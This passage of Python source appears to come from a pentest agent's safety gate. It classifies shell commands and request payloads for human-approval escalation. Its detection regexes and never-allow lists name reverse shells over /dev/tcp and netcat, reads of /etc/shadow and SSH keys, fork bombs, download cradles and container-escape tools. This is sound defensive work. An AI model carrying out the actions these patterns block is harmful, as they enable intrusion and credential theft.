"""Shell-command escalation policy: decide whether a command must pause for human approval.

WHY this exists: the previous gate was one big regex over the raw string. That missed trivially
re-ordered flags (``rm -f -r``), wrappers (``bash -c '…'``, ``sudo``, ``xargs rm``), and chains where only
the second command is dangerous, while escalating harmless words that merely *appear* in arguments
(``grep format file``). This module tokenizes the command shell-style, unwraps wrappers, and applies
per-program rules to argv. It is conservative: anything it cannot parse ESCALATES — it never raises and
never silently allows unparseable input.

Scope note: active scanning tools (nmap, sqlmap, …) are *normal pentest tools* and are not judged here —
scope enforcement lives in ``app.scope``. This module only answers "could this harm the operator's box or
the wider system / run remote code / persist / escalate privileges?".
"""

from __future__ import annotations

import re
import shlex
import sys
from dataclasses import dataclass, field

__all__ = ["Verdict", "classify", "classify_powershell", "classify_cmd", "rule_id_for", "rule_id_of",
           "rule_ids_of", "strip_rule_tag", "NEVER_ALLOWLIST", "HOST_PROTECTED", "SCOPE_RULE_IDS",
           "file_operands", "payload_escalation_reasons", "TARGET_POST_EXPLOIT"]

# Category priority — when several segments escalate, the most severe category is reported.
# ``obfuscated``: deliberately hidden invocation (string-built / backtick / alias-renamed / encoded command).
# ``credential-access``: reads the operator host's credential stores (review tier, see app.autonomy).
_CATEGORY_ORDER = ("unparseable", "destructive", "remote-exec", "obfuscated", "network-exfil", "privilege",
                   "persistence", "system", "credential-access", "none")

_MAX_DEPTH = 8

# --------------------------------------------------------------------------------------------------
# Stable rule ids. Every escalation carries a short kebab-case ``rule_id`` (``Verdict.rule_ids``) so a
# per-pentest "always allow rule X" list can key on it. The verdict travels to the gate as a STRING
# (claude_adapter._escalation_reason joins ``Verdict.reasons`` with "; "), so each reason also ends with a
# parseable tag ``" [rule:<id>]"`` — extract it with :func:`rule_id_of` / :func:`rule_ids_of` (they also map
# the scope / legacy clauses claude_adapter adds without a tag). The human text before the tag is unchanged.
# --------------------------------------------------------------------------------------------------
_TAG_RE = re.compile(r"\s*\[rule:([a-z0-9][a-z0-9-]*)\]\s*$")
_TAG_ANY = re.compile(r"\[rule:([a-z0-9][a-z0-9-]*)\]")

# Scope-gate ids (scope.ScopeVerdict.rule_ids; the gate's scope clause carries no tag — see rule_id_of).
SCOPE_RULE_IDS = ("scope-out-of-scope", "scope-port-unknown", "scope-unknown-destination", "scope-undefined")

# (reason regex, rule id) — first match wins. Reasons are matched lower-cased. Ids are a CONTRACT: renaming one
# silently drops an operator's allow-list entry, so add new ids rather than renaming old ones.
_RULES: tuple[tuple[re.Pattern, str], ...] = tuple((re.compile(p), rid) for p, rid in (
    # --- unparseable / dynamic --------------------------------------------------------------------
    (r"starts a local copy of the target application", "local-target-copy"),
    (r"nesting too deep", "parse-nesting-too-deep"),
    (r"classifier error", "parse-classifier-error"),
    (r"nul bytes", "parse-nul-bytes"),
    (r"could not be parsed safely|cannot tokenize", "parse-error"),
    (r"invokes a command whose name cannot be read", "ps-dynamic-invoke"),
    (r"dynamic command name", "dyn-command-name"),
    (r"invoke-expression of (?:piped input|a value)", "ps-dynamic-iex"),
    (r"script ?block|\$executioncontext|runspace", "ps-dynamic-scriptblock"),
    (r"method whose name cannot", "ps-dynamic-method"),
    (r"start-process.*cannot be read", "ps-dynamic-start-process"),
    (r"wmi.*(?:create|cannot be read)|wmic process call create", "ps-dynamic-wmi-create"),
    (r"com shell", "ps-dynamic-com-shell"),
    (r"reflectively loads", "ps-reflective-load"),
    (r"add-type", "ps-add-type"),
    (r"splatted", "ps-dynamic-splat"),
    (r"alias whose name", "ps-dynamic-alias"),
    (r"encodedcommand payload could not be decoded", "ps-encoded-undecodable"),
    (r"reads its command from stdin", "ps-stdin-command"),
    (r"inline python runs a command that cannot be inspected", "inline-exec-dynamic"),
    # --- obfuscation ------------------------------------------------------------------------------
    (r"builds the command name at run time", "obf-built-command-name"),
    (r"backtick-escaped", "obf-backtick"),
    (r"method name hidden", "obf-method-name"),
    (r"alias through the alias: drive", "obf-alias-drive"),
    (r"defines alias", "obf-alias-rename"),
    (r"base64-encoded powershell", "obf-encoded-command"),
    (r"caret-escaped", "obf-caret"),
    (r"variable substrings", "obf-var-substring"),
    # --- remote code execution --------------------------------------------------------------------
    (r"process substitution", "remote-exec-process-subst"),
    (r"pipes (?:downloaded )?content straight into|download cradle|invoke-expression of downloaded",
     "remote-exec-pipe-to-shell"),
    (r"runs a (?:file|script) this command downloaded", "remote-exec-downloaded-file"),
    (r"pipes content into (?:a shell|an interpreter)", "remote-exec-pipe-to-interpreter"),
    (r"awk program runs shell commands", "exec-awk-system"),
    (r"for /f runs each line", "dyn-cmd-for-exec"),
    (r"mshta|regsvr32|rundll32|msiexec|proxy execution", "remote-exec-lolbin"),
    # --- network ----------------------------------------------------------------------------------
    (r"/dev/tcp.*shell|reverse shell over /dev/tcp", "net-dev-tcp-shell"),
    (r"/dev/tcp.*(?:sensitive|exfil)", "net-dev-tcp-exfil"),
    (r"/dev/tcp.*(?:host|destination) (?:is|cannot)", "net-dev-tcp-dynamic"),
    (r"/dev/tcp|/dev/udp", "net-dev-tcp"),
    (r"shell over the network", "net-shell-bind"),
    (r"hides the real destination", "net-curl-hidden-destination"),
    (r"relays to a service on this machine", "net-local-relay"),
    (r"xargs feeds destinations", "net-xargs-dynamic-destination"),
    (r"follows redirects", "net-follow-redirect"),
    # --- destructive ------------------------------------------------------------------------------
    (r"no-preserve-root", "destructive-rm-no-preserve-root"),
    (r"delete targeting a system", "destructive-delete-system-path"),
    (r"recursive delete", "destructive-rm-recursive"),
    (r"bulk delete|find -delete", "destructive-bulk-delete"),
    (r"forced delete", "destructive-forced-delete"),
    (r"wildcard delete", "destructive-wildcard-delete"),
    (r"irrecoverable overwrite", "destructive-shred"),
    (r"git clean", "destructive-git-clean"),
    (r"git reset --hard", "destructive-git-reset-hard"),
    (r"git push --force", "destructive-git-force-push"),
    (r"git branch -d", "destructive-git-branch-delete"),
    (r"git checkout overwriting", "destructive-git-checkout-overwrite"),
    (r"rewrites history", "destructive-git-rewrite-history"),
    (r"fork bomb", "destructive-fork-bomb"),
    (r"raw (?:disk )?device", "destructive-raw-device-write"),
    (r"dd overwriting a system path", "destructive-dd-system-path"),
    (r"disk / filesystem / boot-level|format a disk volume", "destructive-disk-format"),
    (r"truncate \(", "destructive-truncate"),
    (r"shuts down|reboots|systemctl power|changes runlevel", "destructive-shutdown"),
    (r"kills init|every process", "destructive-kill-all"),
    (r"kills processes by name", "destructive-kill-by-name"),
    (r"\.kill\(\)", "destructive-kill-process"),
    (r"audit logs|event logs", "destructive-clear-logs"),
    (r"crontab -r", "destructive-crontab-remove"),
    (r"removes system packages", "destructive-remove-packages"),
    (r"inline python deletes a directory tree|inline \w+ code calls recursive", "destructive-inline-delete-tree"),
    (r"inline python deletes a file outside", "destructive-inline-delete-outside"),
    (r"inline \w+ code deletes", "destructive-inline-delete-outside"),
    (r"shadow cop|wmi / cim objects", "destructive-shadow-copy-delete"),
    (r"deletes files / directories via \.net|deletes the object", "destructive-dotnet-delete"),
    (r"recycle bin", "destructive-recycle-bin"),
    (r"wsl --unregister", "destructive-wsl-unregister"),
    (r"clears file contents", "destructive-clear-content"),
    # --- privilege --------------------------------------------------------------------------------
    (r"elevated privileges|package install / removal with elevated|runs as root inside wsl", "priv-elevated"),
    (r"system-wide package install", "priv-package-install"),
    (r"recursive ownership change", "priv-chown-recursive"),
    (r"world-writable", "priv-chmod-world-writable"),
    (r"setuid", "priv-setuid"),
    (r"permission / ownership change", "priv-perm-change"),
    (r"execution policy", "priv-execution-policy"),
    (r"runas|as another user", "priv-elevate-process"),
    (r"security-control change", "priv-security-control"),
    (r"account|group membership", "priv-account-change"),
    (r"container / orchestrator engine", "priv-container-engine"),
    (r"container-engine / system socket", "priv-container-socket"),
    # --- persistence ------------------------------------------------------------------------------
    (r"into an autostart / startup folder", "persist-startup-folder"),
    (r"into a shell start-up file", "persist-shell-rc"),
    (r"authorized_keys", "persist-authorized-keys"),
    (r"powershell profile", "persist-ps-profile"),
    (r"git config --global", "persist-git-config-global"),
    (r"wmi event subscription", "persist-wmi-subscription"),
    (r"registry autorun", "persist-registry-autorun"),
    (r"startup|profile|credential path", "persist-startup-write"),
    (r"scheduled task", "persist-scheduled-task"),
    (r"crontab", "persist-cron"),
    (r"launchd", "persist-launchd"),
    (r"boot-time", "persist-boot-service"),
    (r"creates / modifies a (?:windows )?service|enables / modifies a system service|"
     r"creates / modifies a service", "persist-service"),
    # --- system -----------------------------------------------------------------------------------
    (r"changes or stops wsl itself", "system-wsl-manage"),
    (r"firewall|nftables|disables pf", "system-firewall"),
    (r"service", "system-service-stop"),
    (r"registry", "system-registry"),
    (r"kernel", "system-kernel"),
    (r"network interface", "system-iface-down"),
    (r"system path", "system-path-write"),
    # --- operator credential stores ----------------------------------------------------------------
    (r"agent cli credential store", "cred-agent-cli-store"),
    (r"ssh keys / config", "cred-ssh-keys"),
    (r"sonata's own data", "cred-sonata-store"),
    (r"dumps the environment", "cred-env-dump"),
    (r"operator's (?:cloud|registry|browser|developer) credential", "cred-operator-secrets"),
    (r"operator's machine|credential", "cred-store-access"),
    # --- host boundary on the target (request payloads; see payload_escalation_reasons) ----------------
    (r"post-exploitation step on the target's host", "target-post-exploit"),
))

# Ids that must NEVER be put on a per-pentest "always allow" list: irreversible destruction, remote code
# execution / shells, deliberate obfuscation, and anything the classifier could not read at all (allowing
# "unparseable" would allow everything). autonomy's allow-list must refuse (and ignore) these.
NEVER_ALLOWLIST = frozenset({
    "parse-nesting-too-deep", "parse-classifier-error", "parse-nul-bytes", "parse-error", "dyn-command-name",
    "ps-dynamic-invoke", "ps-dynamic-iex", "ps-dynamic-scriptblock", "ps-reflective-load", "ps-encoded-undecodable",
    "obf-built-command-name", "obf-backtick", "obf-method-name", "obf-alias-drive", "obf-alias-rename",
    "obf-encoded-command", "obf-caret", "obf-var-substring",
    "remote-exec-pipe-to-shell", "remote-exec-process-subst", "remote-exec-downloaded-file", "remote-exec-lolbin",
    "net-dev-tcp-shell", "net-dev-tcp-exfil", "net-shell-bind",
    "destructive-rm-no-preserve-root", "destructive-delete-system-path", "destructive-shred",
    "destructive-git-force-push", "destructive-git-rewrite-history", "destructive-fork-bomb",
    "destructive-raw-device-write", "destructive-dd-system-path", "destructive-disk-format", "destructive-shutdown",
    "destructive-kill-all", "destructive-clear-logs", "destructive-remove-packages",
    "destructive-inline-delete-outside", "destructive-shadow-copy-delete", "destructive-recycle-bin",
    "destructive-wsl-unregister",
    "persist-registry-autorun", "persist-wmi-subscription", "priv-security-control",
    "dyn-cmd-for-exec",
    # the operator's credential stores and host persistence (C2): never pre-approvable
    "cred-agent-cli-store", "cred-ssh-keys", "cred-sonata-store",
    "persist-startup-folder", "persist-shell-rc", "persist-authorized-keys", "persist-ps-profile",
    "persist-git-config-global",
    # the operator's other credential stores (cloud / registry / git / browser profiles) and the container
    # engines + sockets on the operator's machine (stop / replace / escape every container): never pre-approvable
    "cred-operator-secrets", "priv-container-engine", "priv-container-socket",
    "scope-out-of-scope",  # the destination dimension has its own toggle (auto_approve_out_of_scope)
    "net-follow-redirect",  # same dimension (a redirect may leave the scope): only auto_approve_out_of_scope
    "target-post-exploit",  # post-exploitation of the TARGET's host (HOST BOUNDARY): a human decides each one
})

# Post-exploitation of the machine RUNNING the target, smuggled inside a request payload (an RCE / SSTI /
# command-injection body that runs `sudo -l`, probes a Docker socket, reads /etc/shadow, …). See prompts.HOST_BOUNDARY.
TARGET_POST_EXPLOIT = "target-post-exploit"


# Ids that protect the OPERATOR'S MACHINE itself (its credential stores, its container engine) and the HOST
# BOUNDARY on the target (post-exploitation of the machine running it). Stronger than NEVER_ALLOWLIST: no
# autonomy toggle (auto_approve_risky / auto_approve_out_of_scope / headless --approve all) auto-approves a
# request carrying one of these — only a human may (autonomy.decide_permission).
HOST_PROTECTED = frozenset({
    "cred-agent-cli-store", "cred-ssh-keys", "cred-sonata-store", "cred-operator-secrets",
    "priv-container-engine", "priv-container-socket", TARGET_POST_EXPLOIT,
})


# ---- request payloads: post-exploitation of the target's host ----------------------------------------------
# Matched on a DECODED, de-obfuscated copy of the payload (URL-encoding up to 3 layers, HTML entities, shell
# quote-splitting like doc''ker / d"o"cker, backslash escapes, ${IFS}, 'a'+'b' string concatenation), so the
# usual ways of slipping a command past a text filter do not hide it.
_PAYLOAD_RULES: tuple[tuple[re.Pattern[str], str], ...] = (
    (re.compile(r"(?<![\w.-])(sudo|doas|pkexec)\s+\S"), "privilege escalation (sudo / doas / pkexec)"),
    (re.compile(r"[\w*?\[\]/.-]*\.sock(?![\w-])"), "a container-engine / system socket (*.sock)"),
    (re.compile(r"\b(nsenter|release_agent|/proc/1/root|linpeas|linenum|pspy|getcap\s+-r)\b"),
     "container-escape / privilege-escalation tooling"),
    (re.compile(r"chmod\s+([ugoa]*\+s|[2467][0-7]{3})\b|-perm\s+[-/]?[246]000\b"), "setuid / setgid abuse or hunting"),
    (re.compile(r"/etc/(shadow|gshadow|sudoers)\b|\.ssh/(id_[a-z0-9]+|authorized_keys)\b"),
     "the host's credential / privilege files (/etc/shadow, sudoers, SSH keys)"),
    (re.compile(r"\bcrontab\b|/etc/cron|/var/spool/cron|systemctl\s+enable"), "persistence (cron / services)"),
    (re.compile(r"/dev/(tcp|udp)/|\bmkfifo\b|\bbash\s+-i\b|\bnc(at)?\b[^|;&\n]*\s-[a-z]*[ec]\b|socat\b[^|;&\n]*exec:"),
     "a reverse / bind shell"),
)


def _decode_payload(text: str, plus_is_space: bool = True) -> str:
    import html
    from urllib.parse import unquote, unquote_plus

    t = str(text or "")
    for _ in range(3):
        u = unquote_plus(t) if plus_is_space else unquote(t)
        if u == t:
            break
        t = u
    t = html.unescape(t)
    t = re.sub(r"\$\{?IFS\}?", " ", t)
    t = re.sub(r"(['\"])\s*\+\s*\1", "", t)   # 'doc' + 'ker' → docker
    t = re.sub(r"''|\"\"", "", t)              # doc''ker / doc""ker → docker
    t = re.sub(r"(?<=\w)['\"](?=\w)", "", t)   # d"o"cker → docker
    t = t.replace("\\", "")
    return t.lower()


_HTTP_CLIENTS = frozenset({"curl", "wget", "http", "https", "xh", "httpie"})
_HTTP_DATA_FLAGS = frozenset({"-d", "--data", "--data-raw", "--data-binary", "--data-urlencode", "--data-ascii",
                              "-F", "--form", "--form-string", "-H", "--header", "--json", "--url", "--post-data",
                              "--body-data"})


def http_client_payloads(cmd: str) -> list[str]:
    """What a shell HTTP client (curl / wget / httpie / xh) SENDS: its URLs and its data / form / header values —
    not the surrounding shell (that is classify()'s job; `sudo curl …` is the shell's own privilege, not a payload)."""
    out: list[str] = []
    for seg in re.split(r"\|\||&&|[|;&\n]", cmd or ""):
        try:
            toks = shlex.split(seg, posix=True)
        except ValueError:
            continue
        idx = next((i for i, t in enumerate(toks) if t.rsplit("/", 1)[-1].lower() in _HTTP_CLIENTS), None)
        if idx is None:
            continue
        args = toks[idx + 1:]
        for i, t in enumerate(args):
            if "://" in t:
                out.append(t)
            flag, eq, val = t.partition("=")
            if t in _HTTP_DATA_FLAGS and i + 1 < len(args):
                out.append(args[i + 1])
            elif eq and flag in _HTTP_DATA_FLAGS:
                out.append(val)
            elif t[:2] in ("-d", "-F", "-H") and len(t) > 2 and not t.startswith("--"):
                out.append(t[2:])
            elif toks[idx].rsplit("/", 1)[-1].lower() in ("http", "https", "xh", "httpie") and "=" in t \
                    and not t.startswith("-"):
                out.append(t)  # httpie / xh request items: field=value, header:value
    return out


def payload_escalation_reasons(*texts: object) -> list[str]:
    """Tagged reasons (``[rule:target-post-exploit]``) when a request payload — URL, body, headers, a raw
    request, or a shell HTTP client's command — would run a post-exploitation step on the target's host.
    [] when clean. Every hit is in :data:`HOST_PROTECTED`: only a human may approve it."""
    blob = "\n".join(str(t) for t in texts if t not in (None, ""))
    if not blob:
        return []
    # form bodies use '+' for a space, code payloads use it to concatenate: judge both readings
    texts = (_decode_payload(blob), _decode_payload(blob, plus_is_space=False))
    hits = [what for rx, what in _PAYLOAD_RULES if any(rx.search(t) for t in texts)]
    if not hits:
        return []
    return [f"the request payload runs a post-exploitation step on the target's host ({'; '.join(hits)}) - "
            f"HOST BOUNDARY: needs the operator's explicit approval [rule:{TARGET_POST_EXPLOIT}]"]


def rule_id_for(category: str, reason: str) -> str:
    """The stable rule id of one (category, reason) hit: a tag already on the reason, else the first matching
    entry of the rule table, else ``<category>-other``."""
    m = _TAG_RE.search(reason or "")
    if m:
        return m.group(1)
    low = (reason or "").lower()
    prefixes = _CATEGORY_PREFIX.get(category or "", ())
    for rx, rid in _RULES:  # the category's own ids first ("deletes registry keys via .NET" is system-registry)
        if rid.startswith(prefixes) and rx.search(low):
            return rid
    for rx, rid in _RULES:
        if rx.search(low):
            return rid
    return f"{category or 'policy'}-other"


_CATEGORY_PREFIX: dict[str, tuple[str, ...]] = {
    "unparseable": ("parse-", "dyn-", "ps-", "inline-exec"), "obfuscated": ("obf-",),
    "remote-exec": ("remote-exec",), "network-exfil": ("net-",), "destructive": ("destructive-",),
    "privilege": ("priv-",), "persistence": ("persist-",), "system": ("system-",),
    "credential-access": ("cred-",),
}


def strip_rule_tag(reason: str) -> str:
    """The human text of a tagged reason (``"recursive delete (rm -r) [rule:x]"`` → ``"recursive delete (rm -r)"``)."""
    return _TAG_RE.sub("", reason or "")


# Untagged clauses the gate (claude_adapter / autonomy) adds itself — mapped so ``rule_ids_of`` covers them.
_GATE_CLAUSES = (
    ("outside the engagement scope", "scope-out-of-scope"),
    ("port could not be determined", "scope-port-unknown"),
    ("network destination could not be determined", "scope-unknown-destination"),
    ("host/port could not be parsed", "scope-unknown-destination"),
    ("needs elevated privileges (sudo / admin)", "legacy-sudo"),
    ("a destructive / irreversible command", "legacy-destructive"),
    ("a privileged system change", "legacy-admin"),
    ("runs an active scan", "legacy-active-scan"),
    ("state-changing http request", "http-write"),
)


def rule_id_of(reason: str) -> str | None:
    """The rule id of ONE reason clause: its ``[rule:<id>]`` tag, else a known gate clause (scope / legacy /
    http), else None."""
    m = _TAG_ANY.search(reason or "")
    if m:
        return m.group(1)
    low = (reason or "").lower()
    return next((rid for phrase, rid in _GATE_CLAUSES if phrase in low), None)


def rule_ids_of(reason_text: str) -> list[str]:
    """All rule ids in a gate reason string (clauses joined by "; " as `_escalation_reason` returns it),
    ordered and de-duplicated. Use this in autonomy's allow-list: allow only when EVERY id is allow-listed and
    none is in :data:`NEVER_ALLOWLIST`; a clause without an id (None) must never be auto-allowed."""
    out: list[str] = []
    for m in _TAG_ANY.finditer(reason_text or ""):
        out.append(m.group(1))
    untagged = _TAG_ANY.sub("", reason_text or "")
    for clause in untagged.split("; "):
        rid = rule_id_of(clause) if clause.strip() else None
        if rid:
            out.append(rid)
    return list(dict.fromkeys(out))


@dataclass
class Verdict:
    """Result of classifying one command line. ``reasons`` is shown verbatim to the operator; each ends with a
    ``[rule:<id>]`` tag (see :func:`rule_id_of`). ``rule_ids`` holds the same ids, most severe first."""

    level: str = "allow"  # "allow" | "escalate"
    reasons: list[str] = field(default_factory=list)
    category: str = "none"
    rule_ids: list[str] = field(default_factory=list)

    @property
    def escalate(self) -> bool:
        return self.level == "escalate"

    @property
    def rule_id(self) -> str | None:
        """The id of the most severe hit (None when allowed)."""
        return self.rule_ids[0] if self.rule_ids else None


class _ParseError(Exception):
    pass


class _Acc:
    """Accumulates (category, reason, rule id) hits across all segments of a command."""

    def __init__(self) -> None:
        self.hits: list[tuple[str, str]] = []
        self.rules: dict[tuple[str, str], str] = {}
        self.win = None  # windows_policy state (aliases / literal vars / downloads), created on demand

    def add(self, category: str, reason: str, rule: str | None = None) -> None:
        if (category, reason) not in self.hits:
            self.hits.append((category, reason))
            self.rules[(category, reason)] = rule or rule_id_for(category, reason)

    def verdict(self) -> Verdict:
        if not self.hits:
            return Verdict()
        def rank(c: str) -> int:
            return _CATEGORY_ORDER.index(c) if c in _CATEGORY_ORDER else 99

        cat = min((c for c, _ in self.hits), key=rank)
        reasons: list[str] = []
        ids: list[str] = []
        seen: set[str] = set()
        for c, r in sorted(self.hits, key=lambda h: rank(h[0])):  # most severe first (stable)
            if r in seen:
                continue
            seen.add(r)
            rid = self.rules.get((c, r)) or rule_id_for(c, r)
            text = strip_rule_tag(r)
            reasons.append(f"{text} [rule:{rid}]")
            if rid not in ids:
                ids.append(rid)
        return Verdict(level="escalate", reasons=reasons, category=cat, rule_ids=ids)


# --------------------------------------------------------------------------------------------------
# Lexing: split a command line into simple-command segments, extracting substitutions.
# --------------------------------------------------------------------------------------------------

@dataclass
class _Segment:
    text: str
    piped: bool  # True when this segment reads stdin from a preceding `|`
    pipeline: int  # index of the pipeline this segment belongs to


def _find_close(s: str, i: int) -> int:
    """Given s[i] just after an opening '(' return index of the matching ')'. Quote/nesting aware."""
    depth = 1
    quote: str | None = None
    n = len(s)
    while i < n:
        c = s[i]
        if quote == "'":
            if c == "'":
                quote = None
        elif c == "\\":
            i += 2
            continue
        elif quote == '"':
            if c == '"':
                quote = None
        elif c in "'\"":
            quote = c
        elif c == "(":
            depth += 1
        elif c == ")":
            depth -= 1
            if depth == 0:
                return i
        i += 1
    raise _ParseError("unbalanced parenthesis / command substitution")


def _lex(command: str) -> tuple[list[_Segment], list[str]]:
    """Split into segments on ; && || | & newline and ( ) groups; return (segments, substitutions)."""
    segs: list[_Segment] = []
    subs: list[str] = []
    if command.startswith(_PS_WRAP):
        # run_powershell's synthetic `powershell -Command <PowerShell text>`: the rest is PowerShell, not POSIX
        # shell — one segment, so script_scan's destination walk sees every host in the PowerShell text.
        # (_classify_text judges this text as PowerShell before ever calling _lex; only the scan gets here.)
        from . import windows_policy as _wp

        return [_Segment(_PS_WRAP + _wp.ps_scan_text(command[len(_PS_WRAP):]).strip(), False, 0)], []
    buf: list[str] = []
    quote: str | None = None
    piped_next = False
    pipeline = 0
    i, n = 0, len(command)

    def flush(next_piped: bool, new_pipeline: bool) -> None:
        nonlocal piped_next, pipeline
        text = "".join(buf).strip()
        buf.clear()
        if text:
            segs.append(_Segment(text, piped_next, pipeline))
        piped_next = next_piped
        if new_pipeline:
            pipeline += 1

    while i < n:
        c = command[i]
        nxt = command[i + 1] if i + 1 < n else ""
        if quote == "'":
            buf.append(c)
            if c == "'":
                quote = None
            i += 1
            continue
        if c == "\\":
            if nxt == "\n":  # line continuation
                buf.append(" ")
            else:
                buf.append(command[i:i + 2])
            i += 2
            continue
        if c == "`":
            j = i + 1
            while j < n and command[j] != "`":
                j += 2 if command[j] == "\\" else 1
            if j >= n:
                raise _ParseError("unbalanced backtick substitution")
            subs.append(command[i + 1:j])
            buf.append("__SUBST__")
            i = j + 1
            continue
        if c in "$<>" and nxt == "(":
            j = _find_close(command, i + 2)
            subs.append(command[i + 2:j])
            buf.append("__SUBST__")
            i = j + 1
            continue
        if quote == '"':
            buf.append(c)
            if c == '"':
                quote = None
            i += 1
            continue
        # unquoted context
        if c in "'\"":
            quote = c
            buf.append(c)
            i += 1
            continue
        if c == "#" and (not buf or buf[-1][-1:].isspace()):
            while i < n and command[i] != "\n":
                i += 1
            continue
        if c in ";\n":
            flush(False, True)
            i += 1
            continue
        if c == "&":
            prev = buf[-1][-1:] if buf else ""
            if prev in ("<", ">") or nxt == ">":  # 2>&1, &>file, >&2 are redirects
                buf.append(c)
                i += 1
                continue
            if nxt == "&":
                flush(False, True)
                i += 2
                continue
            flush(False, True)
            i += 1
            continue
        if c == "|":
            if nxt == "|":
                flush(False, True)
                i += 2
                continue
            flush(True, False)
            i += 2 if nxt == "&" else 1
            continue
        if c in "()":
            flush(False, True)
            i += 1
            continue
        buf.append(c)
        i += 1
    if quote:
        raise _ParseError("unbalanced quotes")
    flush(False, True)
    return segs, subs


def _split_argv(text: str) -> list[str]:
    try:
        return shlex.split(text, posix=True)
    except ValueError as exc:
        raise _ParseError(f"cannot tokenize: {exc}") from exc


# --------------------------------------------------------------------------------------------------
# Rules.
# --------------------------------------------------------------------------------------------------

_SHELLS = {"bash", "sh", "zsh", "dash", "ksh", "ash", "mksh", "fish", "csh", "tcsh", "busybox-sh"}
_INTERPRETERS = {"python", "python2", "python3", "py", "perl", "ruby", "node", "php", "lua"}
_FETCHERS = {"curl", "wget", "fetch", "iwr", "irm", "invoke-webrequest", "invoke-restmethod", "aria2c",
             "http", "https", "lwp-request", "certutil"}
_DELETERS = {"rm", "unlink", "shred", "remove-item", "ri", "del", "erase", "rd", "rmdir", "srm", "wipe"}
_PKG_MANAGERS = {"apt", "apt-get", "aptitude", "yum", "dnf", "pacman", "zypper", "apk", "snap", "pip",
                 "pip3", "npm", "gem", "brew", "port", "emerge", "rpm", "dpkg", "flatpak", "cargo"}
_PRIV_WRAPPERS = {"sudo", "doas", "pkexec", "gsudo", "su", "runas"}
_SYSTEM_PATHS = re.compile(
    r"^(?:/|/\*|~|~/|~/\*|\$home/?|/(?:etc|usr|bin|sbin|boot|lib|lib64|var|opt|root|home|dev|proc|sys|srv)"
    r"(?:/\*?)?|[a-z]:[\\/]?\*?|[a-z]:[\\/]?(?:windows|program files[^\\/]*|users)(?:[\\/].*)?)$",
    re.I,
)
_RAW_DEVICE_WRITE = re.compile(r">\s*/dev/(?:sd|hd|nvme|xvd|vd|mmcblk|disk|md|dm-)", re.I)
_IEX_DOWNLOAD = re.compile(
    r"(?:^|[\s;|&(])(?:iex|invoke-expression)\b[^\n]*?\b(?:iwr|irm|invoke-webrequest|invoke-restmethod|"
    r"downloadstring|downloadfile|net\.webclient)\b", re.I)
_DEV_TCP = re.compile(r"/dev/(?:tcp|udp)/", re.I)
_PS_WRAP = "powershell -Command "  # == windows_policy.PS_WRAP_PREFIX (openai_adapter run_powershell gate text)
_FORK_BOMB = (
    re.compile(r":\s*\(\s*\)\s*\{[^}]*:\s*\|\s*:\s*&?[^}]*\}"),
    re.compile(r"\b([A-Za-z_]\w*)\s*\(\s*\)\s*\{[^}]*\b\1\s*\|\s*\1\b"),
    re.compile(r"%0\s*\|\s*%0"),
)
_INLINE_DELETE = re.compile(
    r"rmtree|os\.removedirs|rimraf|fileutils\.rm_r|remove_dir_all|rmdirsync\s*\(|\brmdir\s*\(|"
    r"\brm\s+-[a-z]*[rR]",
    re.I,
)
# node fs.rm / fs.rmSync with {recursive: true} deletes a directory tree
_INLINE_TREE_OPT = re.compile(r"\brm(?:sync)?\s*\([^)]*recursive\s*:\s*true", re.I | re.S)
# single-file deletes in node / perl / ruby / php — judged by their (literal) path
_INLINE_FILE_DELETE = re.compile(
    r"(?:\bunlink(?:sync)?|\brm(?:sync)?|\bfile\.delete|\bfileutils\.rm(?:_f)?|\bfile\.unlink)\s*"
    r"(?:\(\s*|(?<=unlink)\s+)(?:(['\"`])(?P<lit>[^'\"`]*?)\1|(?P<dyn>[^\s)'\"`;,]))", re.I)
_INLINE_EXEC = re.compile(r"os\.system|os\.popen|subprocess|child_process|\bsystem\s*\(|\bexec[a-z]*\s*\(|"
                          r"\bspawn\s*\(|`", re.I)
# Separators optional: POSIX-style tokenizing eats single backslashes in Windows paths.
_REG_PERSIST = re.compile(r"currentversion\\?(?:run|runonce|policies\\?explorer\\?run)\b|winlogon|"
                          r"image\s*file\s*execution\s*options", re.I)


def _base(tok: str) -> str:
    b = re.split(r"[\\/]", tok)[-1].lower()
    for ext in (".exe", ".com", ".bat", ".cmd"):
        if b.endswith(ext):
            b = b[: -len(ext)]
    return b


def _short_flags(args: list[str]) -> set[str]:
    """Collect single-dash short flag letters (e.g. -rf -> {r,f}); stops at `--`."""
    out: set[str] = set()
    for a in args:
        if a == "--":
            break
        if a.startswith("-") and not a.startswith("--") and len(a) > 1:
            out.update(a[1:])
    return out


def _long_flags(args: list[str]) -> set[str]:
    out: set[str] = set()
    for a in args:
        if a == "--":
            break
        if a.startswith("--"):
            out.add(a.split("=", 1)[0].lower())
    return out


def _win_switches(args: list[str]) -> set[str]:
    return {a.lower().split(":", 1)[0] for a in args if a.startswith("/") and 1 < len(a) <= 12}


def _ps_param(args: list[str], name: str, min_len: int = 2) -> bool:
    """PowerShell accepts any unambiguous prefix of a parameter name (``-Rec`` for ``-Recurse``)."""
    name = name.lower()
    for a in args:
        if a.startswith("-") and len(a) >= min_len:
            p = a[1:].split(":", 1)[0].lower()
            if p and name.startswith(p) and len(p) >= min_len - 1:
                return True
    return False


def _strip_wrappers(argv: list[str], acc: _Acc, ctx: dict) -> list[str] | None:
    """Remove env assignments, reserved words and transparent wrappers (sudo, env, nohup, …).

    Returns the effective argv, or None when the wrapper itself carried an inner command string that was
    already classified (e.g. ``su -c '…'``).
    """
    reserved = {"if", "then", "else", "elif", "do", "while", "until", "!", "{", "}", "time", "fi", "done",
                "coproc", "&"}
    i = 0
    while i < len(argv):
        a = argv[i]
        low = a.lower()
        if re.match(r"^[A-Za-z_][A-Za-z0-9_]*=", a):
            i += 1
            continue
        if low in reserved:
            i += 1
            continue
        base = _base(a)
        if base in _PRIV_WRAPPERS:
            ctx["privileged"] = base
            acc.add("privilege", f"runs with elevated privileges ({base})")
            i += 1
            if base == "su":
                rest = argv[i:]
                for k, r in enumerate(rest):
                    if r in ("-c", "--command") and k + 1 < len(rest):
                        _classify_text(rest[k + 1], acc, ctx["depth"] + 1, ctx["platform"])
                        return None
                return []
            if base == "runas":
                while i < len(argv) and argv[i].startswith("/"):
                    i += 1
                if i < len(argv):
                    _classify_text(" ".join(argv[i:]), acc, ctx["depth"] + 1, ctx["platform"])
                return None
            with_val = {"-u", "-g", "-h", "-p", "-C", "-D", "-r", "-t", "-U", "-T", "-a", "-c"}
            while i < len(argv) and argv[i].startswith("-"):
                if argv[i] == "--":
                    i += 1
                    break
                i += 2 if argv[i] in with_val else 1
            continue
        if base in ("command", "builtin"):
            if i + 1 < len(argv) and argv[i + 1] in ("-v", "-V"):
